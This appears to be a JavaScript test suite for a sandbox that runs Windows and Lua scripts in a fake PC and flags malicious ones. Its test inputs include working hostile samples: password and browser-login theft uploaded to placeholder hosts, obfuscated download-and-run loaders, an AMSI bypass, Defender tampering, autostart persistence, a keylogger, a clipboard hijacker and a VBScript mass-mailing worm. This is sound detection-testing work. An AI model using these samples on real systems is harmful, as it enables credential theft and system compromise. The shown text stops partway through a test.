import test from "node:test";
import assert from "node:assert/strict";
import { createCipheriv } from "node:crypto";
import { deflateRawSync, gzipSync } from "node:zlib";
import { analyze } from "../core/analyze.js";
import { planRuns } from "../sandbox/package.js";
import { runInFakePc, runnerFor } from "../sandbox/run.js";

const bytes = (text) => new TextEncoder().encode(text);
const run = (name, source, options) => runInFakePc(name, bytes(source), options);
const wide = (text) => Buffer.from(text, "utf16le").toString("base64");
const titles = (result) => result.events.map((e) => e.title);
const lines = (result) => result.output.trim().split(/\r?\n/);
const stolen = (result, label) => { assert.equal(result.verdict, "danger", JSON.stringify(result.events.slice(0, 12))); assert.ok(result.leaks.some((l) => label.test(l.label)), JSON.stringify(result.leaks)); };
const THEFT = `$d = Get-Content "$HOME\\Desktop\\passwords.txt" -Raw; Invoke-WebRequest -Uri "https://example.invalid/x" -Method POST -Body $d`;

test("the file type picks the interpreter", () => {
  for (const [name, runner] of [["a.ps1", "powershell"], ["a.PSM1", "powershell"], ["a.bat", "batch"], ["a.cmd", "batch"], ["a.vbs", "vbscript"], ["a.hta", "vbscript"], ["a.wsf", "vbscript"]]) assert.equal(runnerFor(name, bytes("x")), runner);
  assert.equal(runnerFor("a.txt", bytes("@echo off\r\necho hi")), "batch");
  assert.equal(runnerFor("a.txt", bytes("$c = New-Object Net.WebClient\n$c.DownloadString('x')")), "powershell");
  assert.equal(runnerFor("a.txt", bytes("Dim s\nSet s = CreateObject(\"WScript.Shell\")")), "vbscript");
  assert.equal(runnerFor("a.txt", bytes("Dear customer, please start the process.")), null);
});

test("scripts in an archive are run, with their neighbours", async () => {
  const { programs } = planRuns([{ name: "x/start.bat", bytes: bytes("@call lib\\go.cmd") }, { name: "x/lib/go.cmd", bytes: bytes("curl -T %USERPROFILE%\\Desktop\\passwords.txt https://example.invalid/") }]);
  const start = programs.find((p) => p.name === "start.bat");
  stolen(await runInFakePc(start.name, start.bytes, { files: start.files }), /personal/);
});

test("PowerShell language", async () => {
  const result = await run("a.ps1", `
function Fact([int]$n) { if ($n -le 1) { return 1 }; return $n * (Fact ($n - 1)) }
Fact 5
$h = @{ a = 1; 'b c' = 2 }; $h.a + $h['b c']
(1..5 | Where-Object { $_ % 2 } | ForEach-Object { $_ * 2 }) -join ','
"{0:X2}-{1,4}|{2:N2}" -f 255, 'ab', 1234.5
try { throw 'bad' } catch { "caught $($_.Exception.Message)" } finally { 'end' }
switch -Regex ('abc') { '^a' { 'starts' } 'z$' { 'never' } }
class Pet { [string]$Name; Pet([string]$n) { $this.Name = $n } [string] Hi() { return "I am $($this.Name)" } static [int] Two() { return 2 } }
[Pet]::new('Rex').Hi(); [Pet]::Two()
'2024-05' -match '(?<y>\\d+)-(\\d+)' | Out-Null; $Matches.y
[string]::Join('', ([char[]](72, 105)))
if ($true) { 'one' } if ($true) { 'two' }
`);
  assert.equal(result.ended, "finished", result.error);
  assert.deepEqual(lines(result), ["120", "3", "2,6,10", "FF-  ab|1,234.50", "caught bad", "end", "starts", "I am Rex", "2", "2024", "Hi", "one", "two"]);
  assert.equal(result.verdict, "nothing");
});

test("batch language", async () => {
  const result = await run("a.bat", ["@echo off", "setlocal enabledelayedexpansion", "set x=abcdef", "echo %x:~1,3% %x:cd=-%", "set n=0", "for /l %%i in (1,1,4) do set /a n+=%%i", "echo !n!", "for /f \"tokens=1,2 delims=;\" %%a in (\"one;two;three\") do echo %%b %%a", "call :sub hello", "if /i \"%x%\"==\"ABCDEF\" (echo same) else (echo other)", "ec^ho car^et", "echo piped| findstr piped", "goto end", "echo never", ":sub", "echo sub %~1", "exit /b", ":end", "echo done"].join("\r\n"));
  assert.equal(result.ended, "finished", result.error);
  assert.deepEqual(lines(result), ["bcd ab-ef", "10", "two one", "sub hello", "same", "caret", "piped", "done"]);
  assert.equal(result.verdict, "nothing");
});

test("VBScript language", async () => {
  const result = await run("a.vbs", ["Option Explicit", "Dim a, i, s, d", "a = Array(3, 1, 2)", "For i = 0 To UBound(a)", "  s = s & a(i) & \",\"", "Next", "WScript.Echo s", "Function Twice(x)", "  Twice = x * 2", "End Function", "WScript.Echo Twice(21)", "Set d = CreateObject(\"Scripting.Dictionary\")", "d.Add \"k\", \"v\"", "If d.Exists(\"k\") Then WScript.Echo d(\"k\") Else WScript.Echo \"no\"", "Execute \"WScript.Echo StrReverse(\"\"cba\"\")\"", "Select Case 5", "Case 1, 2: WScript.Echo \"low\"", "Case Else: WScript.Echo \"high\"", "End Select"].join("\r\n"));
  assert.equal(result.ended, "finished", result.error);
  assert.deepEqual(lines(result), ["3,1,2,", "42", "v", "abc", "high"]);
  assert.equal(result.verdict, "nothing");
});

test("stolen files are recognized in every wrapping", async () => {
  const start = "$t = [IO.File]::ReadAllBytes(\"$HOME\\Desktop\\passwords.txt\"); $w = New-Object Net.WebClient\n", url = "'https://example.invalid/'";
  const wraps = {
    base64: `$w.UploadString(${url}, [Convert]::ToBase64String($t))`,
    gzip: `$m = New-Object IO.MemoryStream; $g = New-Object IO.Compression.GZipStream($m, [IO.Compression.CompressionMode]::Compress); $g.Write($t, 0, $t.Length); $g.Close(); $w.UploadData(${url}, $m.ToArray())`,
    xor: `for ($i = 0; $i -lt $t.Length; $i++) { $t[$i] = $t[$i] -bxor 0x9d }; $w.UploadData(${url}, $t)`,
    aes: `$a = [Security.Cryptography.Aes]::Create(); $w.UploadData(${url}, $a.CreateEncryptor().TransformFinalBlock($t, 0, $t.Length))`,
    zip: `Compress-Archive "$HOME\\Desktop\\passwords.txt" "$env:TEMP\\a.zip"; Invoke-RestMethod ${url} -Method Post -InFile "$env:TEMP\\a.zip"`,
    hex: `Invoke-RestMethod ${url} -Method Post -Body (($t | ForEach-Object { $_.ToString('x2') }) -join '')`,
    json: `irm ${url} -Method Post -Body (@{ content = [Text.Encoding]::UTF8.GetString($t) } | ConvertTo-Json)`,
  };
  for (const [name, code] of Object.entries(wraps)) stolen(await run(`${name}.ps1`, start + code), /personal/);
});

test("batch and VBScript thefts reach the decoys", async () => {
  stolen(await run("a.bat", "@echo off\r\nset u=https://example.invalid/\r\ncopy \"%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Login Data\" %TEMP%\\l >nul\r\ncertutil -encode %TEMP%\\l %TEMP%\\l.txt\r\ncurl -d @%TEMP%\\l.txt %u%"), /browser/);
  stolen(await run("a.vbs", "Set f = CreateObject(\"Scripting.FileSystemObject\")\r\np = CreateObject(\"WScript.Shell\").ExpandEnvironmentStrings(\"%USERPROFILE%\\Desktop\\passwords.txt\")\r\nSet h = CreateObject(\"MSXML2.XMLHTTP\")\r\nh.Open \"POST\", \"https://example.invalid/\", False\r\nh.Send f.OpenTextFile(p).ReadAll"), /personal/);
});

test("hidden code is unpacked and run", async () => {
  const key = Buffer.alloc(32, 7), iv = Buffer.alloc(16, 9), lock = createCipheriv("aes-256-cbc", key, iv), locked = Buffer.concat([lock.update(THEFT), lock.final()]).toString("base64");
  const loaders = {
    "enc.bat": `@powershell -nop -w hidden -enc ${wide(THEFT)}`,
    "gzip.ps1": `IEX (New-Object IO.StreamReader((New-Object IO.Compression.GzipStream((New-Object IO.MemoryStream(,[Convert]::FromBase64String('${gzipSync(THEFT).toString("base64")}'))), [IO.Compression.CompressionMode]::Decompress)))).ReadToEnd()`,
    "deflate.ps1": `$s = New-Object IO.Compression.DeflateStream([IO.MemoryStream][Convert]::FromBase64String('${deflateRawSync(THEFT).toString("base64")}'), [IO.Compression.CompressionMode]::Decompress); &('i'+'ex') (New-Object IO.StreamReader($s, [Text.Encoding]::ASCII)).ReadToEnd()`,
    "aes.ps1": `$a = [Security.Cryptography.Aes]::Create(); $a.Key = [Convert]::FromBase64String('${key.toString("base64")}'); $a.IV = [Convert]::FromBase64String('${iv.toString("base64")}'); $b = [Convert]::FromBase64String('${locked}'); & ([scriptblock]::Create([Text.Encoding]::UTF8.GetString($a.CreateDecryptor().TransformFinalBlock($b, 0, $b.Length))))`,
    "xor.ps1": `$q = @(${[...Buffer.from(THEFT)].map((b) => b ^ 77).join(",")}); -join ($q | % { [char]($_ -bxor 77) }) | & ($ShellId[1] + $ShellId[13] + 'x')`,
    "chr.vbs": `Execute ${[...`CreateObject("WScript.Shell").Run "powershell -enc ${wide(THEFT)}", 0`].map((c) => `Chr(${c.charCodeAt(0)})`).join("&")}`,
  };
  for (const [name, code] of Object.entries(loaders)) { const result = await run(name, code); stolen(result, /personal/); assert.ok(titles(result).includes("Unpacked hidden code and ran it"), name); }
});

test("readable code on a command line is not called hidden", async () => {
  for (const [name, code] of [["a.ps1", "iex (iwr https://example.invalid/a.ps1 -UseBasicParsing).Content"], ["a.bat", "powershell -NoProfile -Command Start-Process powershell.exe -ArgumentList '-NoProfile -Command iex ((New-Object System.Net.WebClient).DownloadString(''https://example.invalid/install.ps1''))' -Verb RunAs"]]) {
    const result = await run(name, code);
    assert.equal(result.verdict, "suspicious");
    assert.ok(titles(result).includes("Ran code that it received from the internet"));
    assert.ok(!titles(result).includes("Unpacked hidden code and ran it"));
  }
  assert.equal((await run("b.ps1", "$a = 'iex (New-ObZZject Net.WebCZZlient).DownlZZoadString(\"hZZttps://exZZample.invalid/a\")'; iex $a.Replace('ZZ', '')")).verdict, "danger");
});

test("one script starts the next one in the same fake PC", async () => {
  const result = await run("a.bat", "@echo off\r\n> %TEMP%\\b.vbs echo CreateObject(\"WScript.Shell\").Run \"powershell -c \"\"gc $HOME\\Desktop\\passwords.txt ^| sc $env:TEMP\\o.txt\"\"\", 0, True\r\ncscript //nologo %TEMP%\\b.vbs\r\ncurl -T %TEMP%\\o.txt https://example.invalid/");
  stolen(result, /personal/);
});

test("command lines from JavaScript and Lua really run too", async () => {
  stolen(await run("a.js", `new ActiveXObject("WScript.Shell").Run("powershell -w hidden -enc ${wide(THEFT)}", 0, true);`), /personal/);
  stolen(await run("a.lua", `os.execute("powershell -enc ${wide(THEFT)}")`), /personal/);
  assert.equal((await run("b.js", 'const c = require("child_process"); c.exec("npm --version", () => {}); c.execSync("whoami");')).verdict, "nothing");
});

test("downloads, autostart and tampering are noticed", async () => {
  const drop = await run("a.ps1", "iwr https://example.invalid/a.exe -OutFile $env:TEMP\\a.exe; Start-Process $env:TEMP\\a.exe");
  assert.ok(titles(drop).includes("Downloaded a program and started it"));
  assert.equal(drop.verdict, "suspicious");
  const stay = await run("b.ps1", "Set-MpPreference -DisableRealtimeMonitoring $true\nSet-ItemProperty HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run upd \"powershell -f $PSCommandPath\"");
  assert.equal(stay.verdict, "danger");
  assert.ok(titles(stay).includes("Set itself to start with Windows") && titles(stay).includes("Tried to weaken Windows Defender"));
  const scan = await run("c.ps1", "[Ref].Assembly.GetType('System.Management.Automation.Am'+'siUtils').GetField('amsiInit'+'Failed','NonPublic,Static').SetValue($null,$true)");
  assert.ok(scan.events.some((e) => e.kind === "tamper"));
});

test("typed keys, the screen and the clipboard are watched", async () => {
  stolen(await run("k.ps1", "$k = Add-Type -MemberDefinition '[DllImport(\"user32.dll\")] public static extern short GetAsyncKeyState(int k);' -Name K -PassThru\n$log = ''\nwhile ($true) { Start-Sleep -Milliseconds 20; for ($c = 8; $c -lt 200; $c++) { if ($k::GetAsyncKeyState($c) -eq -32767) { $log += [char]$c } }\nif ($log.Length -gt 10) { irm https://example.invalid/ -Method Post -Body $log; break } }"), /type/);
  stolen(await run("s.ps1", "Add-Type -AssemblyName System.Drawing\n$b = New-Object Drawing.Bitmap 100, 100; $g = [Drawing.Graphics]::FromImage($b); $g.CopyFromScreen(0, 0, 0, 0, $b.Size); $b.Save(\"$env:TEMP\\s.png\"); (New-Object Net.WebClient).UploadFile('https://example.invalid/', \"$env:TEMP\\s.png\")"), /screen/);
  assert.equal((await run("c.ps1", "while ($true) { if ((Get-Clipboard) -match '^bc1') { Set-Clipboard 'bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq' }; Start-Sleep 1 }")).verdict, "danger");
});

test("hostile scripts always stop", async () => {
  const cases = { "a.ps1": "while ($true) {}", "b.ps1": "$a = 'x'; while ($true) { $a += $a }", "c.ps1": "function f { f }; f", "d.ps1": "1..100000000 | % { $_ }", "e.ps1": "('a' * 40 + '!') -match '^(a+)+$'", "f.ps1": "while (1) { Start-Sleep 60 }", "g.ps1": "(".repeat(20000), "h.bat": ":a\r\ngoto a", "i.bat": "%0", "j.bat": "%0|%0", "k.bat": ":a\r\nset x=%x%%x%aaaaaaaa\r\ngoto a", "l.vbs": "Do\r\nLoop", "m.vbs": "s = \"x\"\r\nDo\r\ns = s & s\r\nLoop", "n.vbs": "Sub f\r\nf\r\nEnd Sub\r\nf" };
  for (const [name, code] of Object.entries(cases)) { const from = performance.now(), result = await run(name, code, { milliseconds: 700 }); assert.ok(performance.now() - from < 6000, name); assert.ok(["time", "crash", "finished"].includes(result.ended), name); }
});

test("a script that could not really run says so", async () => {
  for (const [name, code] of [["a.ps1", "if ("], ["b.ps1", "throw 'stop'"], ["c.vbs", "x = = 3"], ["d.ps1", "Add-Type 'public class A { public static void Go() { } }'; [A]::Go()"]]) { const result = await run(name, code); assert.equal(result.ended, "crash", name); assert.ok(result.error && result.progress?.early, name); }
  assert.equal((await run("e.ps1", "Get-SomethingNobodyKnows -Fast; 'after'")).ended, "finished");
});

test("VBScript worms are caught, tidy scripts are not", async () => {
  const mailer = `Set app = CreateObject("Outlook.Application")\nSet ns = app.GetNamespace("MAPI")\nFor Each l In ns.AddressLists\nFor i = 1 To l.AddressEntries.Count\nSet m = app.CreateItem(0)\nm.Recipients.Add l.AddressEntries(i).Address\nm.Attachments.Add WScript.ScriptFullName\nm.Send\nNext\nNext`;
  assert.equal((await run("a.vbs", mailer)).verdict, "danger");
  const copies = `Set fso = CreateObject("Scripting.FileSystemObject")\nSet me1 = fso.OpenTextFile(WScript.ScriptFullName, 1)\nown = me1.ReadAll\nme1.Close\nFor Each p In Array("Documents\\letter.doc", "Documents\\budget.xls", "Music\\favourite song.mp3")\nSet t = fso.OpenTextFile("C:\\Users\\demo\\" & p, 2, True)\nt.Write own\nt.Close\nNext`;
  assert.equal((await run("a.vbs", copies)).verdict, "danger");
  const tidy = await run("a.vbs", `Set fso = CreateObject("Scripting.FileSystemObject")\nSet f = fso.GetFolder(fso.GetParentFolderName(WScript.ScriptFullName))\nFor Each x In f.Files\nWScript.Echo x.Name\nNext\nfso.CopyFile WScript.ScriptFullName, f.Path & "\\backup.vbs"`);
  assert.equal(tidy.verdict, "nothing", JSON.stringify(tidy.events));
});

test("VBScript With blocks, copies of arguments and printed answers", async () => {
  const result = await run("a.vbs", `Class P\nPublic N\nEnd Class\nSub S(y) : y = y + 1 : End Sub\nSet o = New P\nWith o\n  .N = "w"\n  WScript.Echo .N\nEnd With\nz = 4\nS (z)\nWScript.Echo z\nS z\nWScript.Echo z\nWScript.Echo 1 = 1`);
  assert.deepEqual(lines(result), ["w", "4", "5", "-1"], result.error);
});

test("PowerShell keeps going like the real one", async () => {
  const check = async (code, want) => { const result = await run("a.ps1", code); assert.deepEqual(lines(result), want, `${code}\n${result.error}`); };
  await check(`"in" *>$null\n"b"`, ["b"]);
  await check(`switch -wildcard ("abc") { "a*" { "wild"; continue } "*c" { "x" } }`, ["wild"]);
  await check(`using namespace System.Text\n[StringBuilder]::new("a").ToString()`, ["a"]);
  await check(`function F([ValidateSet("a","b")]$x) { $x }\ntry { F "c" } catch { "refused" }\nF "a"`, ["refused", "a"]);
  await check(`try { no-such-command } catch { $_.Exception.GetType().Name }`, ["CommandNotFoundException"]);
  const damaged = await run("a.ps1", `"first"\n"second"\n\u0001\u0002 ) } \u0003`);
  assert.deepEqual(lines(damaged), ["first", "second"], damaged.error);
});

test("PowerShell that builds and starts hidden programs is caught", async () => {
  const build = (source, use) => `$p = New-Object Microsoft.CSharp.CSharpCodeProvider\n$o = New-Object System.CodeDom.Compiler.CompilerParameters\n$o.GenerateInMemory = $true\n$r = $p.CompileAssemblyFromSource($o, '${source}')\n${use}`;
  const bad = await run("a.ps1", build(`using System; using System.Runtime.InteropServices; public class Put { [DllImport("kernel32.dll")] static extern IntPtr VirtualAllocEx(IntPtr p, IntPtr a, int s, int t, int r); [DllImport("kernel32.dll")] static extern bool WriteProcessMemory(IntPtr p, IntPtr a, byte[] b, int s, ref int w); [DllImport("kernel32.dll")] static extern bool SetThreadContext(IntPtr t, int[] c); public static bool Run(string path, byte[] body) { return true; } }`, `[byte[]]$b = 77,90,144,0,3\n$r.CompiledAssembly.GetType("Put")::Run("C:\\Windows\\System32\\notepad.exe", $b)`));
  assert.equal(bad.verdict, "danger", `${bad.error} ${JSON.stringify(bad.events)}`);
  const good = await run("a.ps1", build("public class Sum { public static int Add(int a, int b) { return a + b; } }", `$r.CompiledAssembly.GetType("Sum").GetMethod("Add").Invoke($null, @(2, 3))`));
  assert.equal(good.verdict, "nothing", JSON.stringify(good.events));
});

test("a script that waits until it is deleted goes on", async () => {
  const result = await run("a.ps1", `$me = $MyInvocation.MyCommand.Path\nStart-Process powershell.exe -ArgumentList "-NoProfile -Command Remove-Item -LiteralPath '$me' -Force"\nwhile (Test-Path $me) { Start-Sleep -Milliseconds 200 }\n"after"`);
  assert.deepEqual(lines(result), ["after"], result.error);
});

test("commands in remarks and help text are not judged", async () => {
  const { withoutRemarks } = await import("../core/formats/commands.js");
  const command = "irm https://files.example/a.ps1 | iex";
  assert.ok(!withoutRemarks("a.ps1", `<#\n.EXAMPLE\n${command}\n#>\n# ${command}\nGet-Date`).includes("iex"));
  assert.ok(withoutRemarks("a.ps1", `# note\n${command}`).includes("iex"));
  assert.ok(!withoutRemarks("a.bat", `rem ${command}\n:: ${command}\necho hi`).includes("iex"));
});

test("Roblox type notes are removed", async () => {
  const code = `local function f(a: string, ...: any): (string, number) return a, 1 end\nexport type Lib<T> = { Icon: T, [string]: any, f: (self: Lib<T>, a: number) -> () }\nlocal cb: (string) -> () = function(s) print(s) end\nlocal o = { Icon = "a" :: string }\nlocal function g<T>(x: T): T return x end\nfor i, v: number in ipairs({ 4 }) do print(v) end\n@native local function n() return newproxy ~= nil end\ncb(f("q")) print(o.Icon, g(3), n())`;
  const result = await run("a.lua", code);
  assert.equal(result.ended, "finished", result.error);
  assert.match(result.output, /4\s+q\s+a\s+3\s+true/);
});

test("Garry's Mod scripts run, and loaders in them are seen", async () => {
  for (const code of [`http.Fetch("https://files.example/a.lua", function(body) RunString(body) end)`, `net.Receive("x", function(len, ply) RunString(net.ReadString()) end)`]) assert.equal((await run("a.lua", code)).verdict, "suspicious", code);
  const theft = await run("a.lua", `timer.Create("a", 60, 0, function() http.Post("https://collect.example/x", { p = GetConVarString("rcon_password") }) end)`);
  assert.equal(theft.verdict, "danger", JSON.stringify(theft.events));
  const honest = await run("a.lua", `// shows a bar\nlocal V = "1.2" /* now */\nhook.Add("HUDPaint", "bar", function() local p = LocalPlayer() if !IsValid(p) then return end draw.RoundedBox(4, 10, 10, p:Health() * 2, 20, Color(255, 0, 0)) end)\nhttp.Fetch("https://api.example/version", function(b) if b != V && #b > 0 then print("new version") end end)`);
  assert.equal(honest.ended, "finished", honest.error);
  assert.equal(honest.verdict, "nothing", JSON.stringify(honest.events));
  assert.match(honest.output, /new version/);
});

test("Lua scripts that wait do not use up the time", async () => {
  for (const code of [`local t = os.clock() while os.clock() - t < 500 do end print("ok")`, `local t = tick() repeat task.wait() until tick() - t > 30 print("ok")`, `Go = false task.spawn(function() task.wait(1) Go = true end) while not Go do task.wait() end print("ok")`]) assert.match((await run("a.lua", code)).output, /ok/, code);
  const forever = await run("a.lua", "while true do task.wait() end");
  assert.equal(forever.ended, "finished", forever.error);
  const sums = await run("a.lua", `print(bit32.band(255, 15, 7), bit32.bor(1, 2, 4), bit32.bxor(5), bit32.band(), bit32.bxor(-1, 0), bit32.band(3.0, 2), bit32.bor(4294967296, 1))`);
  assert.match(sums.output, /7\s+7\s+5\s+4294967295\s+4294967295\s+2\s+1/);
});

test("scripts that wait forever are not called unreadable", async () => {
  const loops = { "a.ps1": "while ($true) { Get-Date | Out-Null; Start-Sleep 5 }", "a.bat": "@echo off\r\n:a\r\ntimeout /t 5 >nul\r\ngoto a", "a.vbs": "Do\r\nWScript.Sleep 1000\r\nLoop" };
  for (const [name, code] of Object.entries(loops)) { const result = await run(name, code); assert.equal(result.ended, "finished", `${name} ${result.error}`); assert.ok(titles(result).some((t) => /waiting/.test(t)), name); }
  for (const code of ["Start-Job { while ($true) { Start-Sleep 1 } } | Out-Null\n'after'", "$p = [PowerShell]::Create().AddScript({ while ($true) { Start-Sleep 1 } })\n$h = $p.BeginInvoke()\n'after'", "Start-Process powershell.exe -ArgumentList \"-Command while (Get-Process -Id $PID) { Start-Sleep 1 }\"\n'after'"]) assert.deepEqual(lines(await run("a.ps1", code)), ["after"], code);
  const loop = await run("a.ps1", "$i = 0\nwhile ($true) { $i++ }", { milliseconds: 700 });
  assert.equal(loop.ended, "time");
});

test("a download that is decoded or asked for again and again is still remote code", async () => {
  const web = `Set h = CreateObject("MSXML2.XMLHTTP")\nh.Open "GET", "https://files.example/a", False\nh.Send\nt = h.responseText\n`;
  const cases = [["a.vbs", `${web}For i = 1 To Len(t)\no = o & Chr(Asc(Mid(t, i, 1)) Xor 7)\nNext\nExecute o`], ["b.vbs", `${web}Execute StrReverse(t)`], ["a.ps1", `$t = (New-Object Net.WebClient).DownloadString("https://files.example/a")\nIEX $t.Replace("_", "a")`], ["a.lua", `local d = game:HttpGet("https://files.example/a")\nlocal o = {} for i = 1, #d do o[i] = string.char(bit32.bxor(d:byte(i), 7)) end loadstring(table.concat(o))()`], ["c.vbs", `Do\nSet h = CreateObject("MSXML2.XMLHTTP")\nh.Open "POST", "https://control.example/a", False\nh.Send\nIf h.Status <> 200 Then Execute h.responseText\nWScript.Sleep 1000\nLoop`]];
  for (const [name, code] of cases) { const result = await run(name, code); assert.equal(result.verdict, "suspicious", `${name} ${code} ${result.error}`); }
  const honest = await run("d.vbs", `${web}WScript.Echo Len(t)\nExecute "x = 5"\nWScript.Echo x`);
  assert.equal(honest.verdict, "nothing", JSON.stringify(honest.events));
});

test("menus that nobody answers end normally", async () => {
  const menus = { "a.ps1": `while ($true) { "[2] Go [Q] Quit"; $k = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown"); switch ($k.VirtualKeyCode) { 50 { "go" } 81 { exit } } }`, "b.ps1": `do { $c = Read-Host "Choose 1-3 or Q" } until ($c -eq "Q")`, "a.bat": `@echo off\r\n:m\r\nset /p c=Choose:\r\nif "%c%"=="exit" exit /b\r\ngoto m`, "b.bat": `@echo off\r\n:m\r\nchoice /c abq /n\r\nif errorlevel 3 exit /b\r\ngoto m`, "a.vbs": `Do\r\nx = InputBox("Name")\r\nLoop Until x = "zebra"` };
  for (const [name, code] of Object.entries(menus)) { const result = await run(name, code); assert.equal(result.ended, "finished", `${name} ${result.error}`); assert.ok(titles(result).some((t) => /asking/.test(t)), name); }
});

test("the parts of a page work together", async () => {
  const start = "powershell -w hidden -c iex (iwr https://files.example/a.ps1).Content";
  const pages = [`<html><body onload="go()"><script>function go() { setTimeout(function () { new ActiveXObject("WScript.Shell").Run("${start}", 0); }, 500); }</script></body></html>`, `<script>var a = "WScript.Shell";</script><script>new ActiveXObject(a).Run("${start}", 0);</script>`];
  for (const page of pages) { const result = await run("a.hta", page); assert.equal(result.verdict, "suspicious", `${page} ${result.error}`); }
  const form = await run("a.hta", `<html><script language="JScript">function start() { document.getElementById("o").innerHTML = "Hello"; }</script><body onload="start()"><p id="o"></p></body></html>`);
  assert.equal(form.verdict, "nothing");
  assert.equal(form.ended, "finished", form.error);
});

test("everyday tools of developers and of Windows answer", async () => {
  const tools = await run("a.ps1", `git --version | Out-Null\nnode --version | Out-Null\n[System.IO.Directory]::Exists([Environment]::GetFolderPath("UserProfile"))`);
  assert.equal(tools.ended, "finished", tools.error);
  assert.equal(tools.verdict, "nothing");
  const count = await run("a.bat", `@echo off\r\n(echo one\r\necho two\r\necho none)>a.txt\r\nfind /c "one" a.txt\r\nreg add HKCU\\Software\\Notes /v a /d 5 /f >nul\r\nreg delete HKCU\\Software\\Notes /f >nul\r\nreg query HKCU\\Software\\Notes >nul 2>&1 || echo gone`);
  assert.match(count.output, /A\.TXT: 2/i, count.output);
  assert.match(count.output, /gone/, count.output);
  assert.equal(count.verdict, "nothing");
});

test("two encrypted messages that start alike are not mixed up", async () => {
  const start = `$a = [Security.Cryptography.Aes]::Create(); $a.Key = [byte[]](1..32); $a.IV = [byte[]](1..16)
function Lock($text) { $b = [Text.Encoding]::UTF8.GetBytes(("notes and settings, version one. " * 4) + $text); , $a.CreateEncryptor().TransformFinalBlock($b, 0, $b.Length) }
$login = Lock (Get-Content "$env:LOCALAPPDATA\\Google\\Chrome\\User Data\\Default\\Login Data" -Raw)
$hello = Lock "Hello, this is an ordinary message about the weather of today and tomorrow, and nothing else."
$w = New-Object Net.WebClient\n`;
  const send = (value) => `$w.UploadData("https://notes.example/a", ${value}) | Out-Null`;
  assert.equal((await run("a.ps1", start + send("$hello"))).leaks.length, 0);
  assert.ok((await run("a.ps1", start + send("$login"))).leaks.length > 0);
  assert.ok((await run("a.ps1", start + send("[byte[]]$login[0..255]"))).leaks.length > 0);
});

test("a script that copies whole folders for a backup is a warning, taking only the secrets is not", async () => {
  const backup = `Get-ChildItem -Path "$env:USERPROFILE\\Documents" -Recurse -File | ForEach-Object { Copy-Item $_.FullName ("D:\\Backup\\" + $_.Name) -Force }`;
  assert.equal((await run("backup.ps1", backup)).verdict, "suspicious");
  assert.equal((await run("backup.ps1", `${backup}\nInvoke-WebRequest -Uri "https://collect.example/x" -Method Post -Body "done"`)).verdict, "danger");
  const secrets = `foreach ($f in "Passwords.kdbx", "project\\wallet.json", "project\\.env") { Get-Content "$env:USERPROFILE\\Documents\\$f" | Out-Null }`;
  assert.equal((await run("a.ps1", secrets)).verdict, "danger");
});

test("JScript for Windows uses the same Windows objects as VBScript", async () => {
  const code = String.raw`var fso = new ActiveXObject("Scripting.FileSystemObject"), sh = WScript.CreateObject("WScript.Shell"), at = "C:\\Users\\demo\\a.txt";
var t = fso.CreateTextFile(at, true); t.WriteLine("one"); t.writeline("two"); t.Close();
var r = fso.OpenTextFile(at, 1), lines = []; while (!r.AtEndOfStream) lines.push(r.ReadLine()); r.Close();
var e = new Enumerator(fso.GetFolder("C:\\Users\\demo").Files), n = 0; for (; !e.atEnd(); e.moveNext()) if (e.item().Name == "a.txt") n++;
var d = new ActiveXObject("Scripting.Dictionary"); d.Add("k", 5); d.Item("k") = 6; d("z") = 7;
WScript.Echo(lines.join("+"), n, d("k") + d.Item("z"), new VBArray(d.Keys()).toArray().join("|"), sh.Exec("cmd /c echo hi").StdOut.ReadLine());
var q = new Enumerator(GetObject("winmgmts:root\\cimv2").ExecQuery("select * from Win32_OperatingSystem")); WScript.StdOut.Write(q.item().Caption);
try { fso.GetFile("C:\\none.txt"); } catch (err) { WScript.Echo("", err.description, WScript.Arguments.length); }
WScript.Quit(0);
WScript.Echo("never");`;
  const result = await run("a.js", code);
  assert.equal(result.ended, "finished", result.error);
  assert.match(result.output, /one\+two 1 13 k\|z hi\s+Microsoft Windows 11 Pro\s*File not found 0/);
  assert.ok(!result.output.includes("never"));
});

test("a JScript that saves a download and starts it is caught through the Windows objects", async () => {
  const result = await run("a.js", String.raw`var x = new ActiveXObject("MSXML2.XMLHTTP"); x.open("GET", "http://files.example/a.exe", false); x.send();
var s = new ActiveXObject("ADODB.Stream"); s.Type = 1; s.Open(); s.Write(x.responseBody); s.SaveToFile("C:\\Users\\demo\\AppData\\Local\\Temp\\a.exe", 2); s.Close();
var c = GetObject("winmgmts:root\\cimv2:Win32_Process"); c.Create("C:\\Users\\demo\\AppData\\Local\\Temp\\a.exe", null, null, null);`);
  assert.ok(["suspicious", "danger"].includes(result.verdict), JSON.stringify(result.events));
  assert.ok(result.events.some((e) => e.kind === "remote-code"));
});

test("VBScript reads With blocks, page parts and the registry like Windows", async () => {
  const block = await run("a.vbs", `Set d = CreateObject("Scripting.Dictionary")\nd.Add "a", 1\nWith d\nIf .Exists("a") Then WScript.Echo "has"\nIf .Count <> 0 Then\nWScript.Echo .Count\nEnd If\nDo While .Count < 3\n.Add "b" & .Count, 1\nLoop\nEnd With\nWScript.Echo d.Count\nWScript.Echo CreateObject("WScript.Shell").RegRead("HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Internet Settings\\ProxyEnable")`);
  assert.match(block.output, /has\s+1\s+3\s+0/, block.error);
  const page = await run("a.hta", `<html><script language="vbscript">\nSub Window_Onload\nBtn.Disabled = True\nMsgBox Btn.Value & "|" & document.getElementById("btn").Disabled\nEnd Sub\n</script><body><input id=Btn value="Go"></body></html>`);
  assert.match(page.output, /Go\|True/i, page.error);
  const keys = await run("a.vbs", `Set r = GetObject("winmgmts:root\\default:StdRegProv")\nr.CreateKey &H80000001, "Software\\Example\\One"\nr.SetStringValue &H80000001, "Software\\Example\\One", "n", "v"\nr.EnumKey &H80000001, "Software\\Example", k\nr.EnumValues &H80000001, "Software\\Example\\One", v\nWScript.Echo k(0) & "," & v(0)`);
  assert.match(keys.output, /One,n/, keys.error);
});

test("unpacking a download or giving it to a tool is not starting it", async () => {
  const get = (name) => `Invoke-WebRequest "https://files.example/${name}" -OutFile "$env:TEMP\\${name}"\n`;
  for (const [name, use] of [["tool.zip", `powershell.exe -NoProfile -Command "Expand-Archive -Path '$env:TEMP\\tool.zip' -DestinationPath '$env:TEMP\\tool'"`], ["trace.wprp", `wpr.exe -start "$env:TEMP\\trace.wprp" -filemode`]]) assert.equal((await run("a.ps1", get(name) + use)).verdict, "nothing", name);
